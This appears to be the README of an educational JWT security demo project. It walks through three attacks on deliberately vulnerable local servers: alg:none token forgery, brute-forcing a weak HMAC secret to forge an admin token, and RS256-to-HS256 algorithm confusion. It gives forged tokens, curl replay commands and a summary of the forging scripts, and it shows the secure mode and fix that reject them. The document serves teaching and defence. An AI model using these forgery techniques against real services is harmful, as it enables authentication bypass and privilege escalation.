# JWT Security Demo

## Run the servers

Three terminals from the repo root:

Works in fish, bash, and zsh:

```sh
# Secure mode (port 8080)
env DEMO_PASSWORD=demo ADMIN_PASSWORD=admin-pass JWT_SECRET=demo-only-secret-at-least-32-bytes-long ADDR=:8080 go run ./cmd/server

# Vulnerable mode (port 8081): alg:none, weak secret, no expiry check
env MODE=vulnerable DEMO_PASSWORD=demo ADMIN_PASSWORD=admin-pass ADDR=:8081 go run ./cmd/server

# Algorithm-confusion mode (port 8082): RS256 signing, vulnerable verifier
env MODE=confusion DEMO_PASSWORD=demo ADMIN_PASSWORD=admin-pass ADDR=:8082 go run ./cmd/server
```

## Where the forged tokens come from

| Forged token | Source | Why it works |
| --- | --- | --- |
| `alg: none` admin token | Crafted manually with an empty signature | Vulnerable mode trusts `alg: none` and skips signature checking |
| Weak-secret admin token | Captures a normal `student` token, brute-forces its weak HMAC secret offline, then signs an admin token | Vulnerable mode uses the weak secret `secret` and ignores expiration |
| Confusion admin token | Generated at runtime by `forge_confusion.py` using `/api/pubkey` | Verifier trusts `alg: HS256` and uses the RSA public key PEM as the HMAC secret |

None of the forged admin tokens come from `/api/login`. For the weak-secret
attack, login provides a normal `student` token whose signature is used to
recover the weak secret offline.

## Demo 1: Vulnerable mode (`alg: none` + weak-secret brute force)

### Attack A: forge an `alg: none` admin token

No secret is required. Use header `{"alg":"none","typ":"JWT"}`, payload
`{"username":"student","role":"admin"}`, and an empty signature:

```text
header  = base64url({"alg":"none","typ":"JWT"})
payload = base64url({"username":"student","role":"admin"})
token   = header + "." + payload + "."
```

Or generate the token with the script from the repo root:

```fish
set NONE (python3 forge_vulnerable.py none)
echo $NONE
```

Replay it:

```fish
curl -s localhost:8081/api/admin -H "Authorization: Bearer $NONE"
# {"message":"admin panel","username":"student"}  -> 200
```

Browser alternative: open `http://localhost:8081`, log in as `student` /
`demo`, then run in the browser console:

```js
token = "eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1c2VybmFtZSI6InN0dWRlbnQiLCJyb2xlIjoiYWRtaW4ifQ.";
document.getElementById("profileBtn").click();
```

- **Get profile** → `{"username":"student","role":"admin"}`
- **Admin panel** → `200 {"message":"admin panel","username":"student"}`

The same forged token on secure mode (`http://localhost:8080`) returns `401`.

### Attack B: brute-force the weak secret and forge an admin token

**Step 1 — Log in as `student` and capture the normal token:**

Use short lines so terminal paste/wrapping cannot break the command:

```fish
set URL http://localhost:8081
set DATA '{"username":"student","password":"demo"}'
curl -s -XPOST $URL/api/login -H 'Content-Type: application/json' -d $DATA > /tmp/login.json
set TOKEN (python3 -c 'import json;print(json.load(open("/tmp/login.json"))["token"])')
echo $TOKEN
curl -i $URL/api/admin -H "Authorization: Bearer $TOKEN"
# 403 forbidden
```

**Step 2 — Crack the secret offline:**

HS256 computes `signature = HMAC-SHA256(secret, header + "." + payload)`. The
attacker tries candidate secrets from a wordlist, recomputing the HMAC for the
captured token and comparing it with the token signature. A candidate match
reveals the secret; here the weak secret `secret` is found.

**Step 3 — Crack the secret and forge the admin token:**

Run the script on the captured student token and capture the forged token:

```fish
set FORGED (python3 forge_vulnerable.py $TOKEN)
# prints to terminal: recovered secret: secret
```

The script tries candidate secrets offline, recovers `secret`, and outputs the
forged admin token into `FORGED`. To see the token directly:

```fish
echo $FORGED
```

Or run the script without capturing output:

```fish
python3 forge_vulnerable.py $TOKEN
# recovered secret: secret
# eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6InN0dWRlbnQiLCJyb2xlIjoiYWRtaW4iLCJleHAiOjF9.nDhjbNCt0CHpxnyfyzuGzxnPKbhXKq9AI7ZB0bb2xFc
```

The payload is `{"username":"student","role":"admin","exp":1}`; it is
expired, but vulnerable mode ignores `exp`.

**Step 4 — Replay the forged admin token:**

```fish
curl -s localhost:8081/api/admin -H "Authorization: Bearer $FORGED"
# {"message":"admin panel","username":"student"}  -> 200
```

Check secure mode rejects each forged token:

```fish
echo "secure A: "(curl -s -o /dev/null -w "%{http_code}" localhost:8080/api/admin -H "Authorization: Bearer $NONE")
echo "secure B: "(curl -s -o /dev/null -w "%{http_code}" localhost:8080/api/admin -H "Authorization: Bearer $FORGED")
# 401
# 401
```

In bash/zsh, use `TOKEN=$(...)` and `FORGED=$(...)` instead of `set`. Secure
mode rejects the forged token with `401`.

## Demo 2: Algorithm confusion (`RS256` → `HS256`)

The server in confusion mode signs tokens with an RSA private key and serves the
public key at `/api/pubkey`. The vulnerable verifier trusts the token's `alg`
header and, for `HS256`, uses the RSA public key bytes as the HMAC secret.

### Step 1: Log in as a normal user

This shows the starting point: the server returns a normal `RS256` token with
`role: user`. It is **not** the forged token used later.

```fish
curl -s -XPOST localhost:8082/api/login -H 'Content-Type: application/json' -d '{"username":"student","password":"demo"}'
```

Copy the returned `token` and confirm it cannot access admin:

```fish
curl -i localhost:8082/api/admin -H "Authorization: Bearer <token>"
# 403 forbidden

curl -s localhost:8082/api/profile -H "Authorization: Bearer <token>"
# {"username":"student","role":"user"}
```

### Step 2: Fetch the public key

Public keys are not secret:

```fish
curl -s localhost:8082/api/pubkey -o public.pem
```

### Step 3: Forge an `admin` token using only the public key

The server generates a fresh RSA keypair on each start, so the forged token
cannot be hardcoded. `forge_confusion.py` creates it at runtime from
`public.pem`:

Fish:

```fish
set FORGED (python3 forge_confusion.py public.pem)
```

Bash / zsh:

```sh
FORGED=$(python3 forge_confusion.py public.pem)
```

The script builds a new token locally (it does not call `/api/login`):

```text
header  = base64url({"alg":"HS256","typ":"JWT"})
payload = base64url({"username":"student","role":"admin"})
input   = header + "." + payload
sig     = base64url(HMAC-SHA256(key=public.pem bytes, message=input))
print(input + "." + sig)
```

The printed token is captured in `FORGED`. The script uses only Python's
standard library. Optional arguments override the defaults (`student`,
`admin`):

```fish
python3 forge_confusion.py public.pem <username> <role>
```

### Step 4: Replay the forged token

```fish
curl -s localhost:8082/api/admin -H "Authorization: Bearer $FORGED"
# {"message":"admin panel","username":"student"}  -> 200
```

Why it works: the verifier sees `alg: HS256` and uses the RSA public key PEM
bytes as the HMAC secret. The attacker has the exact same bytes, so they can
compute the same signature without the private key.

The fix is `ValidateRS256Strict`: pin the expected algorithm to `RS256` instead
of trusting the token header.

```sh
go test ./internal/token/ -run AlgConfusion -v
```

## Run all tests

```sh
go test ./... -v
```
